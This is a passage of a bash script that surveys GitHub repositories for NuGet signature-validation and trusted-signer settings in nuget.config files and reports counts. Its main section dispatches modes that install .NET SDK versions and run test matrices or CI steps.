  n=0; ok=0; withcfg=0; policy_any=0; root_only=0; sub_only=0; both=0; tools=0
  start=$(date +%s)
  local r head treejson tf rc files tfiles k p isroot rootpol subpol anypol engpol engdir
  local b64 content sha hasreq hastrust truncated
  for r in $repos; do
    now=$(( $(date +%s) - start ))
    if [ "$now" -gt 600 ]; then echo "POP_TIME_BUDGET_HIT=TRUE at repo=$r"; break; fi
    n=$((n+1))
    echo "POP_REPO_$n=$r"
    head="$(gh api "repos/$r/commits/HEAD" --jq .sha 2>"pop.err.$n")"
    rc=$?
    echo "POP_REPO_${n}_HEAD_RC=$rc"
    if [ "$rc" -ne 0 ] || [ -z "$head" ]; then
      echo "POP_REPO_${n}_HEAD_ERR=$(head -1 "pop.err.$n" 2>/dev/null | cut -c1-160)"
      continue
    fi
    echo "POP_REPO_${n}_HEAD=$head"
    treejson="pop.tree.$n.json"
    gh api "repos/$r/git/trees/$head?recursive=1" > "$treejson" 2>"pop.err.$n"
    rc=$?
    echo "POP_REPO_${n}_TREE_RC=$rc"
    if [ "$rc" -ne 0 ] || [ ! -s "$treejson" ]; then
      echo "POP_REPO_${n}_TREE_ERR=$(head -1 "pop.err.$n" 2>/dev/null | cut -c1-160)"
      continue
    fi
    ok=$((ok+1))
    truncated="$(jq -r '.truncated // false' "$treejson" 2>/dev/null)"
    echo "POP_REPO_${n}_TREE_TRUNCATED=$truncated"
    files="$(jq -r '.tree[] | select(.type=="blob") | .path' "$treejson" 2>/dev/null | grep -iE '(^|/)nuget\.config$' || true)"
    tfiles="$(jq -r '.tree[] | select(.type=="blob") | .path' "$treejson" 2>/dev/null | grep -E '(^|/)\.config/dotnet-tools\.json$' || true)"
    echo "POP_REPO_${n}_FILE_COUNT=$(jq -r '.tree | length' "$treejson" 2>/dev/null)"
    echo "POP_REPO_${n}_TOOL_MANIFEST=$([ -n "$tfiles" ] && echo TRUE || echo FALSE)"
    [ -n "$tfiles" ] && tools=$((tools+1))
    if [ -z "$files" ]; then
      echo "POP_REPO_${n}_CFG=NONE"
      continue
    fi
    withcfg=$((withcfg+1))
    rootpol=0; subpol=0; anypol=0; engpol=0; k=0
    while IFS= read -r p; do
      [ -n "$p" ] || continue
      k=$((k+1))
      case "$p" in */*) isroot=FALSE ;; *) isroot=TRUE ;; esac
      echo "POP_REPO_${n}_CFG_${k}_PATH=$p"
      echo "POP_REPO_${n}_CFG_${k}_ROOT=$isroot"
      b64="$(gh api "repos/$r/contents/$p?ref=$head" --jq .content 2>"pop.err.$n")"
      rc=$?
      if [ "$rc" -ne 0 ] || [ -z "$b64" ]; then
        echo "POP_REPO_${n}_CFG_${k}_CONTENT_RC=$rc"
        continue
      fi
      printf '%s' "$b64" | tr -d '\n' | base64 -d > "pop.cfg.$n.$k" 2>/dev/null
      content="$(cat "pop.cfg.$n.$k" 2>/dev/null || true)"
      sha="$(printf '%s' "$content" | sha256sum | awk '{print $1}')"
      hasreq="$(printf '%s' "$content" | grep -c 'signatureValidationMode' || true)"
      hastrust="$(printf '%s' "$content" | grep -c 'trustedSigners' || true)"
      case "$p" in eng/*|*/eng/*) engdir=TRUE ;; *) engdir=FALSE ;; esac
      echo "POP_REPO_${n}_CFG_${k}_CONTENT_RC=0"
      echo "POP_REPO_${n}_CFG_${k}_SHA256=$sha"
      echo "POP_REPO_${n}_CFG_${k}_HAS_REQUIRE=$hasreq"
      echo "POP_REPO_${n}_CFG_${k}_HAS_TRUSTED_SIGNERS=$hastrust"
      echo "POP_REPO_${n}_CFG_${k}_ENG_DIR=$engdir"
      if [ "$hasreq" -gt 0 ] || [ "$hastrust" -gt 0 ]; then
        anypol=$((anypol+1))
        if [ "$isroot" = TRUE ]; then rootpol=$((rootpol+1)); else subpol=$((subpol+1)); fi
        [ "$engdir" = TRUE ] && engpol=$((engpol+1))
      fi
    done <<< "$files"
    echo "POP_REPO_${n}_POLICY_ANY=$anypol"
    echo "POP_REPO_${n}_POLICY_ROOT=$rootpol"
    echo "POP_REPO_${n}_POLICY_SUBDIR=$subpol"
    echo "POP_REPO_${n}_POLICY_ENG=$engpol"
    [ "$anypol" -gt 0 ] && policy_any=$((policy_any+1))
    if [ "$rootpol" -gt 0 ] && [ "$subpol" -eq 0 ]; then root_only=$((root_only+1)); fi
    if [ "$rootpol" -eq 0 ] && [ "$subpol" -gt 0 ]; then sub_only=$((sub_only+1)); fi
    if [ "$rootpol" -gt 0 ] && [ "$subpol" -gt 0 ]; then both=$((both+1)); fi
  done
  echo "POP_SUMMARY_TOTAL=$n"
  echo "POP_SUMMARY_OK=$ok"
  echo "POP_SUMMARY_WITH_ANY_CFG=$withcfg"
  echo "POP_SUMMARY_POLICY_ANY_REPO=$policy_any"
  echo "POP_SUMMARY_POLICY_ROOT_ONLY_REPO=$root_only"
  echo "POP_SUMMARY_POLICY_SUBDIR_ONLY_REPO=$sub_only"
  echo "POP_SUMMARY_POLICY_BOTH_REPO=$both"
  echo "POP_SUMMARY_TOOL_MANIFEST_REPO=$tools"
  echo "POP_DENOMINATOR_OK=$ok"
  echo "POP_END_UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
}

# ---------------------------------------------------------------- main
if [ "$MODE" = "matrix" ]; then
  say "install served trains"
  install_sdk 10.0.405
  install_sdk 11.0.101
  detect_strace
  make_certs
  start_feed
  if [ ! -x "$WORK/sdk10/dotnet" ] || [ ! -x "$WORK/sdk11/dotnet" ]; then
    echo "FATAL_SDK_TRAIN_MISSING=TRUE"
    echo "SDK10_PRESENT=$([ -x "$WORK/sdk10/dotnet" ] && echo TRUE || echo FALSE)"
    echo "SDK11_PRESENT=$([ -x "$WORK/sdk11/dotnet" ] && echo TRUE || echo FALSE)"
    exit 3
  fi
  run_train 10 "$WORK/sdk10" "net10.0"
  run_train 11 "$WORK/sdk11" "net11.0"
elif [ "$MODE" = "population" ]; then
  run_population
elif [ "$MODE" = "ci-default" ] || [ "$MODE" = "ci-write" ]; then
  run_ci "$MODE"
elif [ "$MODE" = "ci-step2" ]; then
  run_step2
else
  echo "FATAL_UNKNOWN_MODE=$MODE"
  exit 2
fi

say "done"
echo "DONE_AT=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
